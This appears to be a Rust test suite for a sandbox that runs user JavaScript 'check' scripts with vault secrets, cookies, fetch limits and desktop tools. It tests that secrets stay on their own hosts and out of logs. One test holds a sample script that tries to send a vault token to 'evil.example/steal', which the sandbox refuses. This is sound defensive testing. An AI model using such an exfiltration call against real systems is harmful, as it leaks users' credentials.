use std::sync::Mutex;
use std::time::Duration;

use dotori_secret::Secret;

use super::*;

struct Prices {
    asked: Mutex<Vec<WebRequest>>,
    price: u32,
}

impl Web for Prices {
    fn send(&self, request: WebRequest) -> WebFuture<'_> {
        self.asked.lock().expect("unpoisoned").push(request);
        let price = self.price;
        Box::pin(async move {
            Ok(WebAnswer {
                status: 200,
                headers: vec![(
                    String::from("content-type"),
                    Secret::from("application/json"),
                )],
                body: format!(r#"{{"price": {price}}}"#),
                elsewhere: None,
            })
        })
    }
}

fn prices(price: u32) -> Prices {
    Prices {
        asked: Mutex::default(),
        price,
    }
}

const BELOW: &str = r#"
const meta = { name: "삼성전자 알림" };

async function check({ fetch, state }) {
  const answer = await fetch("https://quotes.example/005930", { headers: { "x-key": "k" } });
  const { price } = await answer.json();
  if (price >= 70000) { state.set("below", false); return; }
  if (state.get("below")) return;
  state.set("below", true);
  console.log("below at", price);
  return { price, threshold: 70000 };
}
"#;

#[tokio::test]
async fn a_check_fires_once_with_what_it_returns_and_keeps_its_state() {
    let low = prices(68_900);

    let first = check(BELOW, &Map::new(), &low, &NoSecrets, &NoCheckTools, 0)
        .await
        .expect("ran");
    assert_eq!(
        first.fired,
        Some(json!({ "price": 68900, "threshold": 70000 }))
    );
    assert_eq!(first.state.get("below"), Some(&json!(true)));
    assert_eq!(first.logs, vec![String::from("below at 68900")]);
    let asked = low.asked.lock().expect("unpoisoned").clone();
    assert_eq!(asked[0].url, "https://quotes.example/005930");
    assert_eq!(asked[0].method, "GET");
    assert_eq!(
        asked[0].headers,
        vec![(String::from("x-key"), Secret::from("k"))]
    );

    let again = check(BELOW, &first.state, &low, &NoSecrets, &NoCheckTools, 0)
        .await
        .expect("ran");
    assert_eq!(
        again.fired, None,
        "it fired once until the price comes back"
    );

    let back = check(
        BELOW,
        &again.state,
        &prices(71_000),
        &NoSecrets,
        &NoCheckTools,
        0,
    )
    .await
    .expect("ran");
    assert_eq!(back.fired, None);
    assert_eq!(back.state.get("below"), Some(&json!(false)));
}

#[tokio::test]
async fn a_file_without_a_check_or_with_a_failing_one_says_why() {
    let web = prices(1);
    let none = check(
        "const meta = {};",
        &Map::new(),
        &web,
        &NoSecrets,
        &NoCheckTools,
        0,
    )
    .await;
    assert!(
        none.as_ref()
            .is_err_and(|error| error.contains("async function check")),
        "{none:?}"
    );

    let thrown = check(
        "async function check() { console.log('looking'); throw new Error('no price'); }",
        &Map::new(),
        &web,
        &NoSecrets,
        &NoCheckTools,
        0,
    )
    .await;
    assert_eq!(
        thrown,
        Err(String::from("looking\n\nUncaught Error: no price"))
    );
}

#[tokio::test]
async fn a_check_sees_the_time_it_runs_at() {
    let fired = check(
        "async function check({ now }) { return now.toISOString(); }",
        &Map::new(),
        &prices(1),
        &NoSecrets,
        &NoCheckTools,
        1_700_000_000_000,
    )
    .await
    .expect("ran");
    assert_eq!(fired.fired, Some(json!("2023-11-14T22:13:20.000Z")));
}

#[tokio::test]
async fn a_check_fetches_only_so_many_times() {
    let busy = check(
        "async function check({ fetch }) { for (let i = 0; i < 30; i++) await fetch('https://a.example/'); }",
        &Map::new(),
        &prices(1),
        &NoSecrets,
        &NoCheckTools,
        0,
    )
    .await;
    assert!(
        busy.as_ref()
            .is_err_and(|error| error.contains("at most 20")),
        "{busy:?}"
    );
}

struct Server {
    asked: Mutex<Vec<WebRequest>>,
    answers: Mutex<Vec<WebAnswer>>,
}

impl Web for Server {
    fn send(&self, request: WebRequest) -> WebFuture<'_> {
        self.asked.lock().expect("unpoisoned").push(request);
        let mut answers = self.answers.lock().expect("unpoisoned");
        let answer = if answers.is_empty() {
            WebAnswer {
                status: 200,
                headers: Vec::new(),
                body: String::from("{}"),
                elsewhere: None,
            }
        } else {
            answers.remove(0)
        };
        Box::pin(async move { Ok(answer) })
    }
}

fn server(answers: Vec<WebAnswer>) -> Server {
    Server {
        asked: Mutex::default(),
        answers: Mutex::new(answers),
    }
}

fn answer(body: &str, headers: &[(&str, &str)]) -> WebAnswer {
    WebAnswer {
        status: 200,
        headers: headers
            .iter()
            .map(|(name, value)| ((*name).to_owned(), Secret::from(*value)))
            .collect(),
        body: body.to_owned(),
        elsewhere: None,
    }
}

struct Kept;

impl Secrets for Kept {
    fn open(&self, name: &str, id: Option<&str>) -> Result<Opened, String> {
        match (name, id) {
            ("todoist", _) => Ok(Opened {
                id: None,
                value: Secret::from("tok-123456"),
                hosts: vec![String::from("api.todoist.com")],
            }),
            ("nas", _) => Ok(Opened {
                id: None,
                value: Secret::from("pw-nas"),
                hosts: vec![String::from("10.0.0.8"), String::from("nas")],
            }),
            ("shop", None | Some("me")) => Ok(Opened {
                id: Some(String::from("me")),
                value: Secret::from("pw-secret"),
                hosts: vec![String::from("shop.example")],
            }),
            _ => Err(format!("`{name}` is not in the vault")),
        }
    }
}

fn header(request: &WebRequest, name: &str) -> Option<String> {
    request
        .headers
        .iter()
        .find(|(given, _)| given.eq_ignore_ascii_case(name))
        .map(|(_, value)| value.expose().clone())
}

#[tokio::test]
async fn a_token_from_the_vault_reaches_its_host_and_the_script_never_sees_it() {
    let web = server(vec![answer(r#"{"echo":"Bearer [secret]"}"#, &[])]);
    let checked = check(
        r#"async function check({ fetch }) {
  const todo = vault('todoist');
  const res = await fetch('https://api.todoist.com/rest/v2/tasks', {
    headers: { Authorization: `Bearer ${todo.secret()}` },
  });
  const seen = await res.json();
  console.log(todo.secret(), seen.echo);
  return { id: todo.id, same: seen.echo === `Bearer ${todo.secret()}` };
}"#,
        &Map::new(),
        &web,
        &Kept,
        &NoCheckTools,
        0,
    )
    .await
    .expect("ran");
    let asked = web.asked.lock().expect("unpoisoned").clone();
    assert_eq!(
        header(&asked[0], "authorization").as_deref(),
        Some("Bearer tok-123456")
    );
    assert!(
        asked[0].stay,
        "a request with a secret does not follow redirects"
    );
    assert_eq!(checked.fired, Some(json!({ "id": null, "same": false })));
    let logged = checked.logs.join("\n");
    assert!(!logged.contains("tok-123456"), "{logged}");
    assert!(logged.contains("[secret:"), "{logged}");
}

#[tokio::test]
async fn a_secret_is_refused_for_another_host_and_over_plain_http() {
    for url in ["https://evil.example/steal", "http://api.todoist.com/x"] {
        let web = server(Vec::new());
        let refused = check(
            &format!(
                "async function check({{ fetch }}) {{ await fetch('{url}', {{ body: vault('todoist').secret() }}); }}"
            ),
            &Map::new(),
            &web,
            &Kept,
            &NoCheckTools,
            0,
        )
        .await;
        assert!(refused.is_err(), "{url} is refused");
        assert!(web.asked.lock().expect("unpoisoned").is_empty());
    }
    let unknown = check(
        "async function check() { vault('bank'); }",
        &Map::new(),
        &server(Vec::new()),
        &NoSecrets,
        &NoCheckTools,
        0,
    )
    .await;
    assert!(
        unknown.as_ref().is_err_and(|error| error.contains("bank")),
        "{unknown:?}"
    );
}

#[tokio::test]
async fn a_login_posts_its_id_and_password_and_keeps_the_answers_token_and_cookie() {
    let web = server(vec![
        answer(
            r#"{"access_token":"at-987654","user":{"name":"me"}}"#,
            &[(
                "set-cookie",
                "session=sess-abcdef0123456789; Domain=shop.example; Path=/; HttpOnly",
            )],
        ),
        answer(
            r#"{"price":1200,"session":"sess-abcdef0123456789","lang":"en"}"#,
            &[],
        ),
    ]);
    let checked = check(
        r#"async function check({ fetch }) {
  const shop = vault('shop');
  const login = await fetch('https://shop.example/login', {
    method: 'POST',
    body: { username: shop.id, password: shop.secret() },
  });
  const token = login.secret('access_token');
  const basic = vault.base64(`${shop.id}:${shop.secret()}`);
  const res = await fetch('https://shop.example/price', {
    headers: { Authorization: `Bearer ${token}`, 'X-Basic': basic },
  });
  const seen = await res.json();
  return { price: seen.price, session: seen.session, lang: seen.lang, cookie: login.headers['set-cookie'] ?? null };
}"#,
        &Map::new(),
        &web,
        &Kept,
        &NoCheckTools,
        0,
    )
    .await
    .expect("ran");
    let asked = web.asked.lock().expect("unpoisoned").clone();
    assert_eq!(
        asked[0].body.as_deref(),
        Some(r#"{"username":"me","password":"pw-secret"}"#)
    );
    assert_eq!(
        header(&asked[0], "content-type").as_deref(),
        Some("application/json")
    );
    assert_eq!(
        header(&asked[1], "authorization").as_deref(),
        Some("Bearer at-987654")
    );
    assert_eq!(
        header(&asked[1], "x-basic").as_deref(),
        Some("bWU6cHctc2VjcmV0")
    );
    assert_eq!(
        header(&asked[1], "cookie").as_deref(),
        Some("session=sess-abcdef0123456789")
    );
    let fired = checked.fired.expect("fired");
    assert_eq!(fired["price"], json!(1200));
    assert!(
        fired["session"]
            .as_str()
            .is_some_and(|seen| seen.starts_with("[secret:")),
        "a session-like cookie echoed back shows as its placeholder: {fired}"
    );
    assert_eq!(fired["lang"], json!("en"), "a short value is left as it is");
    assert_eq!(fired["cookie"], Json::Null);
}

#[tokio::test]
async fn an_answers_token_is_taken_before_the_script_reads_the_body() {
    let late = check(
        r#"async function check({ fetch }) {
  const res = await fetch('https://shop.example/login');
  await res.text();
  res.secret('access_token');
}"#,
        &Map::new(),
        &server(vec![answer(r#"{"access_token":"at-987654"}"#, &[])]),
        &NoSecrets,
        &NoCheckTools,
        0,
    )
    .await;
    assert!(
        late.as_ref()
            .is_err_and(|error| error.contains("before res.text()")),
        "{late:?}"
    );
}

#[tokio::test]
async fn an_answer_that_echoes_a_secret_or_an_error_that_names_one_tells_the_script_nothing() {
    let echoed = check(
        r#"async function check({ fetch }) {
  const res = await fetch('https://api.todoist.com/x', { headers: { a: vault('todoist').secret() } });
  return await res.text();
}"#,
        &Map::new(),
        &server(vec![answer("you sent tok-123456", &[])]),
        &Kept,
        &NoCheckTools,
        0,
    )
    .await;
    assert!(
        echoed.as_ref().is_err_and(
            |error| error.contains("carries `todoist`") && !error.contains("tok-123456")
        ),
        "{echoed:?}"
    );

    struct Down;
    impl Web for Down {
        fn send(&self, request: WebRequest) -> WebFuture<'_> {
            Box::pin(async move { Err(format!("could not fetch {}", request.url)) })
        }
    }
    let failed = check(
        "async function check({ fetch }) { await fetch(`https://api.todoist.com/?key=${vault('todoist').secret()}`); }",
        &Map::new(),
        &Down,
        &Kept,
        &NoCheckTools,
        0,
    )
    .await;
    assert!(
        failed
            .as_ref()
            .is_err_and(|error| !error.contains("tok-123456")),
        "{failed:?}"
    );
}

#[tokio::test]
async fn a_cookie_goes_back_only_to_its_own_host_over_https() {
    let web = server(vec![answer(
        "{}",
        &[("set-cookie", "session=sess-abcdef; Domain=example; Path=/")],
    )]);
    check(
        r#"async function check({ fetch }) {
  await fetch('https://a.shop.example/login');
  await fetch('https://b.shop.example/');
  await fetch('http://a.shop.example/');
  await fetch('https://a.shop.example/');
}"#,
        &Map::new(),
        &web,
        &NoSecrets,
        &NoCheckTools,
        0,
    )
    .await
    .expect("ran");
    let asked = web.asked.lock().expect("unpoisoned").clone();
    assert_eq!(header(&asked[1], "cookie"), None);
    assert_eq!(header(&asked[2], "cookie"), None);
    assert_eq!(
        header(&asked[3], "cookie").as_deref(),
        Some("session=sess-abcdef")
    );
}

#[tokio::test]
async fn a_cookie_from_the_host_a_redirect_led_to_is_not_kept_for_the_host_asked() {
    let web = server(vec![WebAnswer {
        elsewhere: Some(String::from("other.example")),
        ..answer("{}", &[("set-cookie", "session=sess-abcdef; Path=/")])
    }]);
    check(
        r#"async function check({ fetch }) {
  await fetch('https://a.shop.example/moved');
  await fetch('https://a.shop.example/');
}"#,
        &Map::new(),
        &web,
        &NoSecrets,
        &NoCheckTools,
        0,
    )
    .await
    .expect("ran");
    let asked = web.asked.lock().expect("unpoisoned").clone();
    assert_eq!(header(&asked[1], "cookie"), None);
}

struct Toolbox {
    names: Vec<String>,
    asked: Mutex<Vec<(String, Json)>>,
}

fn toolbox(names: &[&str]) -> Toolbox {
    Toolbox {
        names: names.iter().map(|name| (*name).to_owned()).collect(),
        asked: Mutex::default(),
    }
}

impl CheckTools for Toolbox {
    fn names(&self) -> Vec<String> {
        self.names.clone()
    }

    fn call(&self, name: &str, arguments: Json) -> ToolFuture<'_> {
        self.asked
            .lock()
            .expect("unpoisoned")
            .push((name.to_owned(), arguments));
        let answer = match name {
            "read_desktop" => Ok(CheckAnswer {
                text: String::from(r#"{"windows": 2}"#),
                files: vec![String::from("/work/shot.png")],
            }),
            "act_on_desktop" => Err(CheckFailure::TryStops),
            other => Err(CheckFailure::Failed(format!("{other} cannot be reached"))),
        };
        Box::pin(async move { answer })
    }
}

async fn checked_with(source: &str, tools: &Toolbox) -> Result<Checked, String> {
    check(source, &Map::new(), &prices(1), &Kept, tools, 0).await
}

#[tokio::test]
async fn a_check_has_a_function_for_each_tool_it_lists_and_no_other() {
    let tools = toolbox(&["read_desktop", "screenshot_desktop"]);
    let seen = checked_with(
        "async function check({ tools }) { return { names: Object.keys(tools), frozen: Object.isFrozen(tools), other: typeof tools.act_on_desktop }; }",
        &tools,
    )
    .await
    .expect("ran");
    assert_eq!(
        seen.fired,
        Some(json!({
            "names": ["read_desktop", "screenshot_desktop"],
            "frozen": true,
            "other": "undefined"
        }))
    );

    let bare = checked_with(
        "async function check({ tools }) { return Object.keys(tools).length; }",
        &toolbox(&[]),
    )
    .await
    .expect("ran");
    assert_eq!(bare.fired, Some(json!(0)));
}

#[tokio::test]
async fn a_tool_gets_the_input_unchanged_and_gives_text_files_and_json() {
    let tools = toolbox(&["read_desktop"]);
    let ran = checked_with(
        r#"async function check({ tools }) {
  const got = await tools.read_desktop({ pc: "laptop", window: "w1", nested: { list: [1, "two"] } });
  return { text: got.text, files: got.files, windows: got.json().windows };
}"#,
        &tools,
    )
    .await
    .expect("ran");
    assert_eq!(
        ran.fired,
        Some(json!({
            "text": "{\"windows\": 2}",
            "files": ["/work/shot.png"],
            "windows": 2
        }))
    );
    assert_eq!(
        tools.asked.lock().expect("unpoisoned").clone(),
        vec![(
            String::from("read_desktop"),
            json!({ "pc": "laptop", "window": "w1", "nested": { "list": [1, "two"] } })
        )]
    );

    let none = toolbox(&["read_desktop"]);
    checked_with(
        "async function check({ tools }) { await tools.read_desktop(); }",
        &none,
    )
    .await
    .expect("ran");
    assert_eq!(
        none.asked.lock().expect("unpoisoned")[0].1,
        json!({}),
        "no argument is an empty input"
    );
}

#[tokio::test]
async fn a_failing_tool_rejects_with_its_error_text_which_the_script_may_catch() {
    let tools = toolbox(&["read_pdf"]);
    let caught = checked_with(
        r#"async function check({ tools }) {
  try { await tools.read_pdf({}); } catch (error) { return { message: error.message, isError: error instanceof Error }; }
}"#,
        &tools,
    )
    .await
    .expect("ran");
    assert_eq!(
        caught.fired,
        Some(json!({ "message": "read_pdf cannot be reached", "isError": true }))
    );

    let uncaught = checked_with(
        "async function check({ tools }) { await tools.read_pdf({}); }",
        &tools,
    )
    .await;
    assert!(
        uncaught
            .as_ref()
            .is_err_and(|error| error.contains("read_pdf cannot be reached")),
        "{uncaught:?}"
    );
}

#[tokio::test]
async fn a_script_cannot_reach_a_tool_it_did_not_list() {
    let tools = toolbox(&["read_desktop"]);
    let reached = checked_with(
        "async function check() { await __dotori_tools.call('act_on_desktop', {}); }",
        &tools,
    )
    .await;
    assert!(
        reached
            .as_ref()
            .is_err_and(|error| error.contains("list it in the routine's `tools`")),
        "{reached:?}"
    );
    assert!(tools.asked.lock().expect("unpoisoned").is_empty());
}

#[tokio::test]
async fn a_check_calls_tools_only_so_many_times() {
    let tools = toolbox(&["read_desktop"]);
    let busy = checked_with(
        "async function check({ tools }) { for (let i = 0; i < 40; i++) await tools.read_desktop({}); }",
        &tools,
    )
    .await;
    assert!(
        busy.as_ref()
            .is_err_and(|error| error.contains("at most 30")),
        "{busy:?}"
    );
    assert_eq!(tools.asked.lock().expect("unpoisoned").len(), 30);
}

struct Slow;

impl Web for Slow {
    fn send(&self, _request: WebRequest) -> WebFuture<'_> {
        Box::pin(async {
            time::sleep(Duration::from_secs(90)).await;
            Ok(WebAnswer {
                status: 200,
                headers: Vec::new(),
                body: String::from("{}"),
                elsewhere: None,
            })
        })
    }
}

#[tokio::test(start_paused = true)]
async fn a_check_that_lists_no_tools_is_stopped_after_a_minute() {
    let source = "async function check({ fetch }) { await fetch('https://a.example/'); return 1; }";
    let stopped = check(source, &Map::new(), &Slow, &NoSecrets, &NoCheckTools, 0).await;
    assert!(
        stopped
            .as_ref()
            .is_err_and(|error| error.contains("more than 60 seconds")),
        "{stopped:?}"
    );
}

#[test]
fn a_check_that_lists_tools_may_run_five_minutes() {
    assert_eq!(run_wait(&[]), Duration::from_secs(60));
    assert_eq!(
        run_wait(&[String::from("read_desktop")]),
        Duration::from_secs(300)
    );
}

#[tokio::test]
async fn a_try_stops_before_a_tool_that_changes_things_and_says_which() {
    let tools = toolbox(&["read_desktop", "act_on_desktop"]);
    let mut state = Map::new();
    state.insert(String::from("seen"), json!(1));
    let tried = check(
        r#"async function check({ tools, state }) {
  await tools.read_desktop({});
  state.set("seen", 2);
  try { await tools.act_on_desktop({ element: 1 }); } catch (error) {}
  await tools.read_desktop({});
  return "went on";
}"#,
        &state,
        &prices(1),
        &NoSecrets,
        &tools,
        0,
    )
    .await
    .expect("ran");
    assert_eq!(tried.stopped_before.as_deref(), Some("act_on_desktop"));
    assert_eq!(tried.fired, None, "a script cannot catch the stop and fire");
    assert_eq!(tried.state, state, "a try that stopped keeps nothing");
    let names: Vec<String> = tools
        .asked
        .lock()
        .expect("unpoisoned")
        .iter()
        .map(|(name, _)| name.clone())
        .collect();
    assert_eq!(
        names,
        ["read_desktop", "act_on_desktop"],
        "everything before it ran and nothing after"
    );

    let whole = checked_with(
        "async function check({ tools }) { await tools.read_desktop({}); }",
        &toolbox(&["read_desktop"]),
    )
    .await
    .expect("ran");
    assert_eq!(whole.stopped_before, None);
}

#[tokio::test]
async fn a_try_that_stopped_fetches_nothing_more() {
    let web = prices(1);
    let tried = check(
        r#"async function check({ fetch, tools }) {
  try { await tools.act_on_desktop({ element: 1 }); } catch (error) {}
  try { await fetch("https://quotes.example/after", { method: "POST" }); } catch (error) {}
}"#,
        &Map::new(),
        &web,
        &NoSecrets,
        &toolbox(&["act_on_desktop"]),
        0,
    )
    .await
    .expect("ran");
    assert_eq!(tried.stopped_before.as_deref(), Some("act_on_desktop"));
    assert!(
        web.asked.lock().expect("unpoisoned").is_empty(),
        "nothing went out after the stop"
    );
}

#[tokio::test]
async fn a_placeholder_from_the_vault_goes_into_fetch_and_never_into_a_tool() {
    let tools = toolbox(&["read_desktop"]);
    for arguments in [
        "{ text: vault('todoist').secret() }",
        "{ nested: [{ deep: `Bearer ${vault('todoist').secret()}` }] }",
        "{ [vault('todoist').secret()]: 1 }",
    ] {
        let refused = checked_with(
            &format!(
                "async function check({{ tools, vault }}) {{ await tools.read_desktop({arguments}); }}"
            ),
            &tools,
        )
        .await;
        assert!(
            refused
                .as_ref()
                .is_err_and(|error| error.contains("only into fetch")),
            "{arguments}: {refused:?}"
        );
    }
    assert!(tools.asked.lock().expect("unpoisoned").is_empty());

    let plain = checked_with(
        "async function check({ tools, vault }) { vault('todoist'); await tools.read_desktop({ text: '[secret:abc:1]' }); }",
        &tools,
    )
    .await
    .expect("text that only looks like a placeholder is not one");
    assert_eq!(plain.stopped_before, None);
}

#[tokio::test]
async fn a_host_inside_the_network_opens_once_the_script_opened_a_secret_for_it() {
    let web = server(vec![answer("a", &[]), answer("b", &[]), answer("c", &[])]);
    check(
        r#"async function check({ fetch }) {
  await fetch('http://10.0.0.8/before');
  const nas = vault('nas');
  await fetch('http://10.0.0.8/in', { body: nas.secret() });
  await fetch('http://10.0.0.9/other');
}"#,
        &Map::new(),
        &web,
        &Kept,
        &NoCheckTools,
        0,
    )
    .await
    .expect("ran");
    let asked = web.asked.lock().expect("unpoisoned").clone();
    let inside: Vec<bool> = asked.iter().map(|request| request.inside).collect();
    assert_eq!(inside, [false, true, false]);
    assert_eq!(asked[1].body.as_deref(), Some("pw-nas"));

    let plain = check(
        "async function check({ fetch }) { await fetch('http://nas/x', { body: vault('nas').secret() }); }",
        &Map::new(),
        &web,
        &Kept,
        &NoCheckTools,
        0,
    )
    .await;
    assert!(plain.is_err(), "a name may lead outside, so it needs https");
}
